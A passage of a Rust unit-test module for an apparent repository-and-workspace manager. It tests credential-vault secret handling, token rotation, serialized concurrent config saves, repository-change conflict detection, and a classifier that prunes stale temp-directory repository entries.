            resolve_setup_script_from(&settings, &defaults, "/repo"),
            None,
        );
    }

    #[test]
    fn resolve_setup_script_null_override_falls_through() {
        let mut settings = RepoSettingsMap::default();
        settings.repos.insert(
            "/repo".to_string(),
            RepoSettingsEntry {
                setup_script: None,
                ..RepoSettingsEntry::default()
            },
        );
        let defaults = RepoDefaultsConfig {
            setup_script: "yarn install".to_string(),
            ..RepoDefaultsConfig::default()
        };
        assert_eq!(
            resolve_setup_script_from(&settings, &defaults, "/repo"),
            Some("yarn install".to_string()),
        );
    }

    // --- Vault-backed secrets: failure must never look like absence (#488-5576) ---

    /// Restore the read-fault flag even if the test panics, so one failure cannot
    /// cascade into every later test in the binary.
    struct ReadFaultGuard;
    impl Drop for ReadFaultGuard {
        fn drop(&mut self) {
            crate::credentials::MOCK_FAIL_READS.store(false, std::sync::atomic::Ordering::SeqCst);
        }
    }
    fn fail_vault_reads() -> ReadFaultGuard {
        crate::credentials::MOCK_FAIL_READS.store(true, std::sync::atomic::Ordering::SeqCst);
        ReadFaultGuard
    }

    /// The core of the bug: a keychain that cannot be read used to be indistinguishable
    /// from a keychain holding nothing. `*_exists` went false, which made
    /// `preserve_redacted_app_config_secrets` skip the field, and the next save reached
    /// the one `persist_secret` branch that calls `credentials::delete`.
    #[test]
    fn a_vault_read_failure_keeps_the_exists_flag() {
        let _fault = fail_vault_reads();
        let mut plaintext = String::new();

        let out = hydrate_one_secret(
            crate::credentials::Credential::RemoteSessionToken,
            &mut plaintext,
            true, // config.json said a secret is there
            "session token",
        );

        assert!(
            out.exists,
            "an unreadable vault must not be reported as an absent secret"
        );
        assert!(!out.migrated);
    }

    /// And the flag it keeps is what makes deletion unreachable: `persist_secret` with
    /// an empty value returns early on `exists == true` instead of deleting.
    #[test]
    fn keeping_the_flag_stops_the_next_save_from_deleting_the_secret() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        crate::credentials::set(
            crate::credentials::Credential::RemoteSessionToken,
            "live-token",
        )
        .expect("seed vault");

        // exists=true is what a read failure now preserves.
        let kept = persist_secret(crate::credentials::Credential::RemoteSessionToken, "", true)
            .expect("persist");
        assert!(kept);
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken)
                .expect("vault readable"),
            Some("live-token".to_string()),
            "the secret must survive a save that could not read it"
        );

        // The contrast: a genuinely absent secret (exists=false) still gets cleaned up.
        let kept = persist_secret(
            crate::credentials::Credential::RemoteSessionToken,
            "",
            false,
        )
        .expect("persist");
        assert!(!kept);
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken)
                .expect("vault readable"),
            None
        );
    }

    /// Plaintext still in config.json must move into the vault AND flag the file for
    /// rewriting, otherwise the cleartext copy survives on disk indefinitely.
    #[test]
    fn plaintext_migration_reports_that_the_file_must_be_rewritten() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let mut cfg = AppConfig::default();
        cfg.services.auth.session_token = "legacy-plaintext".to_string();

        assert!(
            hydrate_app_config_secrets(&mut cfg),
            "a migration must ask for a rewrite"
        );
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken)
                .expect("vault readable"),
            Some("legacy-plaintext".to_string())
        );
        assert!(cfg.services.auth.session_token_exists);
    }

    /// Nothing to migrate → no rewrite. Loading the config must not write to disk on
    /// every start.
    #[test]
    fn a_plain_load_does_not_ask_for_a_rewrite() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let _ = crate::credentials::delete(crate::credentials::Credential::RemoteSessionToken);
        let _ = crate::credentials::delete(crate::credentials::Credential::RelayToken);
        let _ = crate::credentials::delete(crate::credentials::Credential::PushVapidPrivateKey);

        let mut cfg = AppConfig::default();
        assert!(!hydrate_app_config_secrets(&mut cfg));
    }

    // --- Serialized writes (#488-5576) ---

    /// Rotation used to update `state.session_token` and the file but never
    /// `state.config`. A later unrelated save then wrote the stale in-memory token back
    /// to the vault, resurrecting the credential the user had just rotated away.
    #[test]
    fn rotation_survives_a_later_unrelated_save() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();

        let rotated = rotate_session_token(&state).expect("rotate");
        assert_eq!(*state.session_token.read(), rotated);
        assert_eq!(
            state.config.read().services.auth.session_token,
            rotated,
            "the in-memory config must carry the new token, not the old one"
        );

        // An unrelated save that says nothing about tokens.
        commit_config_change(&state, |current| {
            let mut next = current.clone();
            next.font_size = 18;
            Ok(next)
        })
        .expect("unrelated save");

        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken)
                .expect("vault readable"),
            Some(rotated.clone()),
            "the unrelated save must not resurrect the pre-rotation token"
        );
        assert_eq!(state.config.read().font_size, 18);
    }

    /// Lost update: two writers used to read the same snapshot and the second one's
    /// write erased the first one's field. Serializing read-merge-persist keeps both.
    #[test]
    fn concurrent_saves_do_not_lose_each_other() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = std::sync::Arc::new(crate::state::tests_support::make_test_app_state());

        let a = {
            let state = state.clone();
            std::thread::spawn(move || {
                for _ in 0..20 {
                    commit_config_change(&state, |c| {
                        let mut n = c.clone();
                        n.font_size = 18;
                        Ok(n)
                    })
                    .expect("save a");
                }
            })
        };
        let b = {
            let state = state.clone();
            std::thread::spawn(move || {
                for _ in 0..20 {
                    commit_config_change(&state, |c| {
                        let mut n = c.clone();
                        n.services.server.enabled = true;
                        Ok(n)
                    })
                    .expect("save b");
                }
            })
        };
        a.join().expect("thread a");
        b.join().expect("thread b");

        let final_cfg = state.config.read().clone();
        assert_eq!(final_cfg.font_size, 18, "writer A's field was lost");
        assert!(
            final_cfg.services.server.enabled,
            "writer B's field was lost"
        );

        // And disk agrees with memory — the last write in the lock is the one persisted.
        let on_disk = load_app_config();
        assert_eq!(on_disk.font_size, 18);
        assert!(on_disk.services.server.enabled);
    }

    /// `load_app_config`'s secret-migration branch calls `save_app_config` directly,
    /// with no lock of its own. Before the lock-ownership split this raced against
    /// `commit_config_change`'s critical section; now `save_app_config` acquires
    /// `CONFIG_WRITE_LOCK` itself, so a concurrent call blocks until the in-progress
    /// commit releases it.
    #[test]
    fn secret_migration_save_serializes_with_concurrent_commit() {
        use std::sync::{Arc, Mutex};
        use std::thread;
        use std::time::Duration;

        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = Arc::new(crate::state::tests_support::make_test_app_state());
        let log: Arc<Mutex<Vec<&'static str>>> = Arc::new(Mutex::new(Vec::new()));

        let commit = {
            let state = state.clone();
            let log = log.clone();
            thread::spawn(move || {
                commit_config_change(&state, |c| {
                    log.lock().unwrap().push("a_holding_lock");
                    thread::sleep(Duration::from_millis(200));
                    let mut n = c.clone();
                    n.font_size = 18;
                    Ok(n)
                })
                .expect("commit");
                log.lock().unwrap().push("a_done");
            })
        };

        // Give the commit thread time to acquire CONFIG_WRITE_LOCK and enter its
        // sleep before starting the "unprotected" migration-style save.
        thread::sleep(Duration::from_millis(50));

        let migration_save = {
            let state = state.clone();
            let log = log.clone();
            thread::spawn(move || {
                let cfg = state.config.read().clone();
                log.lock().unwrap().push("b_start");
                save_app_config(cfg).expect("save b");
                log.lock().unwrap().push("b_done");
            })
        };

        commit.join().expect("commit thread");
        migration_save.join().expect("migration_save thread");

        let log = log.lock().unwrap();
        let pos = |needle: &str| log.iter().position(|e| *e == needle).expect(needle);
        assert!(
            pos("b_start") < pos("a_done"),
            "test setup invalid — b did not attempt while a held the lock: {log:?}"
        );
        assert!(
            pos("b_done") > pos("a_done"),
            "save_app_config completed while commit_config_change still held \
             CONFIG_WRITE_LOCK — the two writers raced instead of serializing: {log:?}"
        );
    }

    /// The test above proves the migration branch's *write* serializes against a
    /// concurrent writer. This proves the branch's *read* does too: `load_app_config`
    /// reads config.json before any lock is acquired, so a concurrent writer's newer
    /// value can land on disk between that read and the migration write — which then
    /// republishes the stale value it already had in hand, silently reverting the
    /// concurrent writer's update. The concurrent writer here is `ConfigFile::update`
    /// (not `commit_config_change`, which derives its payload from `state.config` and
    /// would overwrite our disk-seeded plaintext secret with the default, empty one and
    /// defeat the migration trigger).
    #[test]
    #[serial_test::serial]
    fn secret_migration_read_is_atomic_with_a_concurrent_writer() {
        use std::sync::{Arc, Mutex};
        use std::thread;
        use std::time::Duration;

        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let mut seed = AppConfig::default();
        seed.services.auth.session_token = "plaintext-secret".to_string();
        seed.font_size = 1;
        std::fs::write(
            dir.path().join(APP_CONFIG_FILE),
            serde_json::to_string_pretty(&seed).unwrap(),
        )
        .unwrap();

        let log: Arc<Mutex<Vec<&'static str>>> = Arc::new(Mutex::new(Vec::new()));

        let writer = {
            let log = log.clone();
            thread::spawn(move || {
                ConfigFile::<AppConfig>::new(APP_CONFIG_FILE)
                    .update(|cfg| {
                        log.lock().unwrap().push("a_holding_lock");
                        thread::sleep(Duration::from_millis(200));
                        cfg.font_size = 99;
                        true
                    })
                    .expect("writer update");
                log.lock().unwrap().push("a_done");
            })
        };

        // Give the writer time to acquire CONFIG_WRITE_LOCK and enter its sleep
        // before starting the unprotected migration read.
        thread::sleep(Duration::from_millis(50));

        let reader = {
            let log = log.clone();
            thread::spawn(move || {
                log.lock().unwrap().push("b_start");
                let cfg = load_app_config();
                log.lock().unwrap().push("b_done");
                cfg
            })
        };

        writer.join().expect("writer thread");
        let seen = reader.join().expect("reader thread");

        {
            let log = log.lock().unwrap();
            let pos = |needle: &str| log.iter().position(|e| *e == needle).expect(needle);
            assert!(
                pos("b_start") < pos("a_done"),
                "test setup invalid — the reader did not attempt while the writer held \
                 the lock: {log:?}"
            );
        }

        assert_eq!(
            seen.font_size, 99,
            "load_app_config's own return value still carries the value it read before \
             the concurrent writer finished — the read and the migration write must be \
             one atomic critical section"
        );
        let on_disk: AppConfig = serde_json::from_str(
            &std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(
            on_disk.font_size, 99,
            "the migration branch's write clobbered the concurrent writer's newer \
             value on disk with the stale value load_app_config read earlier"
        );
    }

    #[test]
    #[serial_test::serial]
    fn repository_delta_updates_one_id_without_losing_layout_or_other_records() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let repo_a = serde_json::json!({"path":"/a","displayName":"A","branches":{}});
        let repo_b = serde_json::json!({"path":"/b","displayName":"B","branches":{}});
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/a": repo_a.clone(), "/b": repo_b.clone()},
            "repoOrder": ["/a", "/b"],
            "activeRepoPath": "/b",
            "groups": {"g": {"id":"g","name":"Work","repoOrder":["/b"]}},
            "groupOrder": ["g"],
            "migrationMarker": {"keep": true}
        }))
        .expect("seed repositories");

        let repo_a_updated = serde_json::json!({
            "path":"/a",
            "displayName":"Renamed A",
            "branches":{}
        });
        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{"id":"/a","before":repo_a,"after":repo_a_updated.clone()}],
            "groups": []
        }))
        .expect("apply repository delta");

        let saved = load_repositories();
        assert_eq!(saved["repos"]["/a"], repo_a_updated);
        assert_eq!(saved["repos"]["/b"], repo_b);
        assert_eq!(saved["repoOrder"], serde_json::json!(["/a", "/b"]));
        assert_eq!(saved["activeRepoPath"], serde_json::json!("/b"));
        assert_eq!(saved["groups"]["g"]["name"], serde_json::json!("Work"));
        assert_eq!(saved["groupOrder"], serde_json::json!(["g"]));
        assert_eq!(saved["migrationMarker"], serde_json::json!({"keep":true}));
    }

    #[test]
    #[serial_test::serial]
    fn repository_delta_rejects_a_stale_same_record_update_without_overwriting_it() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let original = serde_json::json!({"path":"/repo","displayName":"Original","branches":{}});
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/repo": original.clone()},
            "repoOrder": ["/repo"]
        }))
        .expect("seed repositories");

        let first = serde_json::json!({"path":"/repo","displayName":"First","branches":{}});
        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{"id":"/repo","before":original.clone(),"after":first.clone()}],
            "groups": []
        }))
        .expect("first update");

        let second = serde_json::json!({"path":"/repo","displayName":"Second","branches":{}});
        let error = save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{"id":"/repo","before":original,"after":second}],
            "groups": []
        }))
        .expect_err("stale update must conflict");

        assert!(
            error.contains("repository configuration conflict"),
            "{error}"
        );
        assert!(error.contains("/repo"), "{error}");
        assert_eq!(load_repositories()["repos"]["/repo"], first);
    }

    #[test]
    #[serial_test::serial]
    fn independent_repository_additions_merge_their_order_membership() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {}, "repoOrder": [], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        for (path, name) in [("/a", "A"), ("/b", "B")] {
            save_repositories(serde_json::json!({
                "mutationVersion": 1,
                "repos": [{
                    "id": path,
                    "before": null,
                    "after": {"path":path,"displayName":name,"branches":{}}
                }],
                "groups": [],
                "repoOrder": {"before":[],"after":[path]}
            }))
            .expect("independent add must compose");
        }

        let saved = load_repositories();
        assert_eq!(saved["repos"].as_object().map(|repos| repos.len()), Some(2));
        let order = saved["repoOrder"].as_array().expect("repoOrder array");
        assert!(order.contains(&serde_json::json!("/a")));
        assert!(order.contains(&serde_json::json!("/b")));
    }

    #[test]
    #[serial_test::serial]
    fn independent_group_additions_merge_their_order_membership() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {}, "repoOrder": [], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        for (id, name) in [("a", "Alpha"), ("b", "Beta")] {
            save_repositories(serde_json::json!({
                "mutationVersion": 1,
                "repos": [],
                "groups": [{
                    "id": id,
                    "before": null,
                    "after": {"id":id,"name":name,"color":"","collapsed":false,"repoOrder":[]}
                }],
                "groupOrder": {"before":[],"after":[id]}
            }))
            .expect("independent group add must compose");
        }

        let saved = load_repositories();
        assert_eq!(
            saved["groups"].as_object().map(|groups| groups.len()),
            Some(2)
        );
        let order = saved["groupOrder"].as_array().expect("groupOrder array");
        assert!(order.contains(&serde_json::json!("a")));
        assert!(order.contains(&serde_json::json!("b")));
    }

    #[test]
    #[serial_test::serial]
    fn group_order_and_active_selection_conflicts_are_explicit() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let group = serde_json::json!({
            "id":"g", "name":"Original", "color":"", "collapsed":false, "repoOrder":[]
        });
        replace_repositories_for_test(serde_json::json!({
            "repos": {
                "/a":{"path":"/a"},
                "/b":{"path":"/b"},
                "/c":{"path":"/c"}
            },
            "repoOrder": ["/a", "/b", "/c"],
            "activeRepoPath": "/a",
            "groups": {"g":group.clone()},
            "groupOrder": ["g"]
        }))
        .expect("seed repositories");

        let renamed = serde_json::json!({
            "id":"g", "name":"Renamed", "color":"", "collapsed":false, "repoOrder":[]
        });
        save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[{"id":"g","before":group.clone(),"after":renamed}]
        }))
        .expect("rename group");
        let group_error = save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[{
                "id":"g",
                "before":group,
                "after":{"id":"g","name":"Original","color":"#fff","collapsed":false,"repoOrder":[]}
            }]
        }))
        .expect_err("stale group update must conflict");
        assert!(group_error.contains("group 'g'"), "{group_error}");

        save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[],
            "activeRepoPath":{"before":"/a","after":"/b"}
        }))
        .expect("change active repository");
        let active_error = save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[],
            "activeRepoPath":{"before":"/a","after":"/c"}
        }))
        .expect_err("stale active selection must conflict");
        assert!(active_error.contains("active repository"), "{active_error}");

        save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[],
            "repoOrder":{"before":["/a","/b","/c"],"after":["/b","/a","/c"]}
        }))
        .expect("first reorder");
        let order_error = save_repositories(serde_json::json!({
            "mutationVersion":1,
            "repos":[],
            "groups":[],
            "repoOrder":{"before":["/a","/b","/c"],"after":["/a","/c","/b"]}
        }))
        .expect_err("incompatible reorder must conflict");
        assert!(order_error.contains("repoOrder"), "{order_error}");
    }

    /// Seed one repository whose single branch carries a diffstat, and hand back
    /// a builder for "the same record with these fields overridden" — the shape
    /// every derived-field test needs on both sides of a mutation.
    fn seed_repo_with_diffstat(additions: i64, display_name: &str) -> serde_json::Value {
        seed_repo_with_diffstat_keyed("branches", additions, display_name)
    }

    /// The same record under either entry key. `branches` is what a document
    /// written before workspaces existed holds; `workspaces` is what every client
    /// writes after the identity migration. Both must be stripped of their derived
    /// fields, or the drift storm this whole mechanism exists to prevent comes back
    /// the moment a user's config is migrated.
    fn seed_repo_with_diffstat_keyed(
        entries_key: &str,
        additions: i64,
        display_name: &str,
    ) -> serde_json::Value {
        serde_json::json!({
            "path": "/ego",
            "displayName": display_name,
            "activeBranch": "master",
            entries_key: {
                "master": {
                    "workspaceId": "master",
                    "branchName": "master",
                    "additions": additions,
                    "deletions": 2787,
                    "isMerged": false,
                    "lastActiveTerminal": "term-261",
                    "lastCommitTs": 1788155882000i64,
                    "terminals": []
                }
            }
        })
    }

    #[test]
    #[serial_test::serial]
    fn a_drifted_diffstat_under_the_workspaces_key_does_not_block_an_intent_change() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat_keyed("workspaces", 357, "ego")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat_keyed("workspaces", 331, "ego"),
                "after": seed_repo_with_diffstat_keyed("workspaces", 331, "Ego renamed")
            }],
            "groups": []
        }))
        .expect("a stale diffstat must not reject a rename under the workspaces key");

        assert_eq!(
            load_repositories()["repos"]["/ego"]["displayName"],
            "Ego renamed"
        );
    }

    #[test]
    #[serial_test::serial]
    fn a_competing_edit_under_the_workspaces_key_still_conflicts() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat_keyed("workspaces", 331, "Renamed elsewhere")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        let error = save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat_keyed("workspaces", 331, "ego"),
                "after": seed_repo_with_diffstat_keyed("workspaces", 331, "Renamed here")
            }],
            "groups": []
        }))
        .expect_err("stripping derived fields must not swallow a real competing edit");
        assert!(error.contains("repository '/ego'"), "{error}");
    }

    /// The one save that crosses the migration: disk still holds `branches`, the
    /// client's baseline is the document it read from disk, and the record it
    /// writes back is workspace-keyed. Reject this and a user who upgrades can
    /// never save again.
    #[test]
    #[serial_test::serial]
    fn the_save_that_migrates_branches_to_workspaces_is_accepted() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat_keyed("branches", 331, "ego")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat_keyed("branches", 331, "ego"),
                "after": seed_repo_with_diffstat_keyed("workspaces", 331, "ego")
            }],
            "groups": []
        }))
        .expect("the migrating save must be accepted");

        let saved = load_repositories();
        assert!(saved["repos"]["/ego"]["workspaces"].is_object(), "{saved}");
        assert!(saved["repos"]["/ego"]["branches"].is_null(), "{saved}");
    }

    #[test]
    #[serial_test::serial]
    fn a_derived_field_that_drifted_under_us_does_not_block_an_intent_change() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        // Disk already moved on: another window recomputed the diffstat.
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat(357, "ego")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        // This window still believes 331, and wants to rename the repo.
        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat(331, "ego"),
                "after": seed_repo_with_diffstat(331, "Ego renamed")
            }],
            "groups": []
        }))
        .expect("a stale diffstat must not reject a rename");

        let saved = load_repositories();
        assert_eq!(saved["repos"]["/ego"]["displayName"], "Ego renamed");
    }

    #[test]
    #[serial_test::serial]
    fn a_competing_edit_to_an_intent_field_still_conflicts() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        // Another window renamed it — a real competing edit, not a recomputed number.
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat(331, "Renamed elsewhere")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        let error = save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat(331, "ego"),
                "after": seed_repo_with_diffstat(331, "Renamed here")
            }],
            "groups": []
        }))
        .expect_err("a competing rename must still conflict");
        assert!(error.contains("repository '/ego'"), "{error}");
    }

    #[test]
    #[serial_test::serial]
    fn a_change_confined_to_derived_fields_still_persists() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/ego": seed_repo_with_diffstat(331, "ego")},
            "repoOrder": ["/ego"], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        // Ignoring derived fields in the conflict check must not make them
        // unwritable: the sidebar cache still has to move.
        save_repositories(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/ego",
                "before": seed_repo_with_diffstat(331, "ego"),
                "after": seed_repo_with_diffstat(357, "ego")
            }],
            "groups": []
        }))
        .expect("a derived-only update must persist");

        let saved = load_repositories();
        assert_eq!(
            saved["repos"]["/ego"]["branches"]["master"]["additions"],
            357
        );
    }

    // ── Stale-temp repository classifier / repair (#763-d219) ─────────────

    /// A nonexistent path guaranteed to fall under a recognized temp root on
    /// any machine running this test — `std::env::temp_dir()` itself, not a
    /// hardcoded `/tmp`, so it matches whatever this OS/CI actually resolves.
    fn stale_temp_candidate_path() -> String {
        std::env::temp_dir()
            .join("tuic-763-d219-stale-repo-does-not-exist")
            .to_string_lossy()
            .to_string()
    }

    fn shell_workspace_json() -> serde_json::Value {
        serde_json::json!({
            "workspaceId": "main",
            "branchName": "main",
            "kind": "main",
            "isMain": false,
            "isShell": true,
            "parentRepoPath": null,
            "worktreePath": null,
            "terminals": [],
            "savedTerminals": [],
            "hadTerminals": false,
            "lastActiveTerminal": null,
            "additions": 0,
            "deletions": 0,
            "isMerged": false,
            "lastCommitTs": null,
        })
    }

    /// A repository record matching every criterion of the classifier —
    /// mutate a clone of this in each "survives" test to flip exactly one
    /// criterion and prove it alone is enough to spare the row.
    fn stale_temp_repo_json(path: &str) -> serde_json::Value {
        serde_json::json!({
            "path": path,
            "displayName": "stale-repo",
            "initials": "",
            "isGitRepo": false,
            "expanded": true,
            "collapsed": false,
            "parked": false,
            "workspaces": { "main": shell_workspace_json() },
            "activeWorkspaceId": "main",
        })
    }

    #[test]
    fn classifies_a_ghost_matching_every_criterion() {
        let path = stale_temp_candidate_path();
        let repo = stale_temp_repo_json(&path);
        let candidate =
            classify_stale_temp_repo(&path, &repo).expect("must classify as stale-temp");
        assert_eq!(candidate.path, path);
        assert_eq!(candidate.display_name, "stale-repo");
    }

    #[test]
    fn survives_when_the_local_path_exists() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().to_string_lossy().to_string();
        let repo = stale_temp_repo_json(&path);
        assert!(
            classify_stale_temp_repo(&path, &repo).is_none(),
            "a path that still exists on disk must never be swept up"
        );
    }

    #[test]
    fn only_not_found_metadata_errors_prove_the_path_is_missing() {
        assert!(metadata_error_proves_missing(&std::io::Error::from(
            std::io::ErrorKind::NotFound
        )));
        for kind in [
            std::io::ErrorKind::PermissionDenied,
            std::io::ErrorKind::InvalidData,
            std::io::ErrorKind::Other,
        ] {
            assert!(
                !metadata_error_proves_missing(&std::io::Error::from(kind)),
                "{kind:?} must preserve the repository row"
            );
        }
    }

    #[test]
    fn survives_outside_a_recognized_temp_root() {
        // Nonexistent, non-git, empty-shell — everything a real ghost looks
        // like — except it is not under a temp root. A legitimate repository
        // on an unmounted drive or a machine the user is away from looks
        // exactly like this, and must survive.
        let path = "/Users/boss/Gits/offline-project-not-mounted-right-now".to_string();
        let repo = stale_temp_repo_json(&path);
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    #[test]
    fn survives_when_is_git_repo_is_not_explicitly_false() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo.as_object_mut().unwrap().remove("isGitRepo");
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    #[test]
    fn survives_a_repo_with_more_than_one_workspace() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["feature"] = shell_workspace_json();
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    #[test]
    fn survives_a_workspace_with_a_live_terminal() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["main"]["terminals"] = serde_json::json!(["term-1"]);
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    #[test]
    fn survives_a_workspace_with_saved_terminals() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["main"]["savedTerminals"] = serde_json::json!([{"agentType": null}]);
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    // RED: repository_intent_view_ignores_derived_cleanup_record — catches: a refresh-derived
    // cleanup record counted as a competing edit, turning every save into a conflict.
    #[test]
    fn repository_intent_view_ignores_derived_cleanup_record() {
        let record = |tip: &str| {
            Some(serde_json::json!({"workspaces": {"w": {
                "branchName": "w",
                "cleanup": {"proof": {"tip": tip}, "decision": {"eligible": false}}
            }}}))
        };
        assert_eq!(
            repository_intent_view(&record("aaa")),
            repository_intent_view(&record("bbb"))
        );
    }

    #[test]
    fn survives_a_workspace_with_diffstat_or_commit_state() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["main"]["additions"] = serde_json::json!(3);
        assert!(classify_stale_temp_repo(&path, &repo).is_none());

        let mut repo2 = stale_temp_repo_json(&path);
        repo2["workspaces"]["main"]["lastCommitTs"] = serde_json::json!(1_726_000_000);
        assert!(classify_stale_temp_repo(&path, &repo2).is_none());
    }

    #[test]
    fn survives_a_repo_with_a_connection_id_or_initials() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["connectionId"] = serde_json::json!("remote-1");
        assert!(classify_stale_temp_repo(&path, &repo).is_none());

        let mut repo2 = stale_temp_repo_json(&path);
        repo2["initials"] = serde_json::json!("MP");
        assert!(classify_stale_temp_repo(&path, &repo2).is_none());
    }

    #[test]
    fn survives_a_parked_repo() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["parked"] = serde_json::json!(true);
        assert!(
            classify_stale_temp_repo(&path, &repo).is_none(),
            "a repo the user deliberately parked is never a ghost"
        );
    }

    #[test]
    fn survives_when_is_shell_is_missing() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["main"]
            .as_object_mut()
            .unwrap()
            .remove("isShell");
        assert!(
            classify_stale_temp_repo(&path, &repo).is_none(),
            "isShell must be explicitly true, never merely absent"
        );
    }

    #[test]
    fn survives_when_is_shell_is_false() {
        let path = stale_temp_candidate_path();
        let mut repo = stale_temp_repo_json(&path);
        repo["workspaces"]["main"]["isShell"] = serde_json::json!(false);
        assert!(classify_stale_temp_repo(&path, &repo).is_none());
    }

    #[test]
    fn survives_a_path_traversal_out_of_the_temp_root() {
        // Lexically starts with the temp root by component prefix, but a `..`
        // component means it does not actually resolve under it.
        let escaped = std::env::temp_dir()
            .join("..")
            .join("legit-project")
            .to_string_lossy()
            .to_string();
        let repo = stale_temp_repo_json(&escaped);
        assert!(
            classify_stale_temp_repo(&escaped, &repo).is_none(),
            "a path containing `..` must never be treated as living under a temp root"
        );
    }

    #[test]
    #[serial_test::serial]
    fn repair_removes_only_the_named_stale_temp_rows_and_writes_a_backup() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let ghost_path = stale_temp_candidate_path();
        replace_repositories_for_test(serde_json::json!({
